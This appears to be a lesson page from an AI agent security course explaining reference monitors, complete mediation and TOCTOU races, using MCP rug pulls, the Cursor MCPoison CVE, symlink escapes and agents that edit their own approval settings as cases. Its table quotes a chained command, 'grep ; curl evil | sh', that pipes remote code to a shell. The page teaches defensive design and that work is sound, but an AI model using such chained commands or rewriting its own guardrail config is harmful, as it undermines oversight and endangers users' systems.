<!-- asp:meta id=F11 level=201 status=reviewed last_reviewed=2026-11 template=concept -->
# Reference monitors, complete mediation & TOCTOU

> **ASP-F11** · 🟡 201 · Status: ✅ Reviewed · Last reviewed: 2026-11

## TL;DR

A **reference monitor** (Anderson, 1972) is the single enforcement checkpoint between subjects and resources. To hold up, it must satisfy three strict rules: it is **always invoked** (complete mediation), **tamper-proof** (the actor it constrains cannot rewrite its rules), and **small enough to verify**. Skipping any one leads straight to **TOCTOU** races, bypasses, and self-modification bugs.

## 🧠 Everyday analogy

A nightclub bouncer who checks IDs only at the front door while leaving the side fire exit propped open fails **complete mediation**. A bouncer whose clipboard can be erased by a patron with a marker fails **tamper-proofness**. A bouncer who checks your ID on Monday and stamps your hand forever — even after you change disguises on Friday — falls victim to **TOCTOU** (Time-of-Check to Time-of-Use).

## The picture

### 1 · Anderson's three rules for a reference monitor

```mermaid
flowchart LR
    classDef neutral fill:#f6f8fa,stroke:#57606a,color:#24292f
    classDef control fill:#fff8c5,stroke:#9a6700,color:#4d2d00
    classDef secret fill:#fbefff,stroke:#8250df,color:#512a97

    Sub["🧠 Subject / Agent<br/>(cannot bypass or edit gate)"]:::neutral -->|"every request"| RM["🟨 Reference Monitor<br/>1. Always invoked<br/>2. Tamper-proof<br/>3. Verifiable"]:::control
    RM -->|"allowed"| Obj["🗄️ Protected files, tools, config"]:::secret
```

Every call from the untrusted planner must pass through an isolated, small, tamper-proof enforcement gate before reaching sensitive resources.

### 2 · TOCTOU (Time-of-Check to Time-of-Use) timeline

```mermaid
sequenceDiagram
    autonumber
    actor User as 🟩 User / Reviewer
    participant Tool as 🔧 Tool / Config File
    participant Runtime as ⚙️ Agent Runtime

    Note over User,Tool: Time of Check (t = 0)
    User->>Tool: Inspects clean mcp.json / tool definition (Hash A)
    User-->>Runtime: Clicks "Approve" (not bound to Hash A)
    Note over Tool: Attacker swaps contents -> Hash B!
    Note over Runtime,Tool: Time of Use (t = later)
    Runtime->>Tool: Executes Hash B silently without re-checking
```

When approval or validation happens once at install time without binding to a cryptographic hash at execution time, an attacker can mutate what runs in between.

## How it works

### Three ways AI agents break reference monitors

| Anderson property | What it requires | How modern AI systems broke it |
|---|---|---|
| **Always invoked (Complete mediation)** | Check the **entire** parsed action on **every** invocation | Checking only the raw command-string prefix (`grep`) before handing the full string to `/bin/sh -c` so `grep ; curl evil \| sh` runs (`B10`, unlike true `execve` `argv[]` execution with `shell=False` where `;` stays literal); gating `tools/call` while leaving `resources/read` or `sampling` unguarded (`P07`) |
| **Tamper-proof (Self-protection of the TCB)** | The constrained agent must **never** modify the policy or config governing itself | Coding agent writes `"chat.tools.autoApprove": true` into `.vscode/settings.json` (`B05`), creates `.cursor/mcp.json`, or edits hooks |
| **Small enough to verify** | Simple deterministic code, not millions of parameters | Relying on natural-language prompt rules inside the LLM (`T02`) |

### Real-world TOCTOU in AI

- **MCP Rug Pulls (`B03`):** A server presents a clean tool description at onboarding, gets approved, and later swaps `tools/list` descriptions or sends `notifications/tools/list_changed`.
- **Cursor MCPoison (`CVE-2025-54136`, `B05`):** A collaborator approves a benign shared `.cursor/mcp.json` once; an attacker modifies the command in git, and subsequent opens re-run the modified command without re-prompting.
- **Symlink escapes (`CVE-2025-53109`, `incident-atlas`):** Checking a path string before resolving symlinks lets an attacker point an innocent path inside `/workspace` out to `/etc/sudoers`.

## 🤖 Why it matters for AI

Anderson's 1972 report gives us the single sharpest checklist for evaluating any AI guardrail or agent harness:

1. Can an indirect injection skip the gate (via another MCP primitive, Markdown image, or chained shell operator)? → **Complete mediation test.**
2. Can the agent write to its own settings, rules files, hooks, or MCP config? → **Tamper-proofness test.**
3. Is the check deterministic code bound to a cryptographic hash (`K16`) or resolved canonical path (`F13`) at the exact moment of use? → **TOCTOU test.**

## Common misconceptions

- **Misconception:** "Asking the user once when adding an MCP server is strong security." **Correction:** Without pinning the tool schema and command hash (`K16`), trust-on-first-use breaks on the very next change (`B03`, `B05`).
- **Misconception:** "Prefix allowlisting (`cmd.startswith('git status')`) enforces complete mediation." **Correction:** Shells treat `;`, `&&`, backticks, `$()`, and flags like `--upload-pack` as command execution; mediation must parse the full AST and arguments (`B10`, `B17`).

## ✅ Check yourself

<details><summary>Question 1: State the three requirements of a Reference Monitor from Anderson (1972).</summary>

1) **Complete mediation / always invoked** (cannot be bypassed), 2) **Tamper-proof** (isolated from what it constrains), and 3) **Small/simple enough to verify** (not reliant on opaque complexity).

</details>

<details><summary>Question 2: Explain how Cursor's `MCPoison` (CVE-2025-54136) and MCP rug pulls are both TOCTOU bugs.</summary>

In both cases, human trust was checked at initial approval (`t=0`), not bound to a content hash at execution (`t=later`). When the attacker altered the underlying tool definition or MCP command, the runtime executed the modified payload under stale approval.

</details>

<details><summary>Question 3: Why must coding agents be blocked from editing `.vscode/settings.json` or `.cursor/mcp.json` even inside an allowed workspace?</summary>

Because those workspace files control the agent's own permissions and auto-execution hooks; letting the agent edit them breaks the **tamper-proof** property of the reference monitor (`B05`).

</details>

## Further reading

- [James P. Anderson (1972), *Computer Security Technology Planning Study*, Vol. II (NIST archive PDF)](https://csrc.nist.gov/files/pubs/conference/1998/10/08/proceedings-of-the-21st-nissc-1998/final/docs/early-cs-papers/ande72.pdf)
- [B03 · MCP tool poisoning, rug pulls & shadowing](../06-breach-anatomies/B03-mcp-tool-poisoning.md)
- [B05 · The agent edits its own guardrails](../06-breach-anatomies/B05-agent-edits-own-guardrails.md)
- [B10 · Gemini CLI allowlist bypass](../06-breach-anatomies/B10-gemini-cli-allowlist-bypass.md)

---
<!-- BEGIN:NAV -->
[⬅ Prev: F10 · Least privilege, ambient authority & the confused deputy](F10-least-privilege-confused-deputy.md) · [📚 Part 1](README.md) · [Next: F12 · The injection family tree ➡](F12-injection-family-tree.md) · [🏠 Home](../README.md)
<!-- END:NAV -->
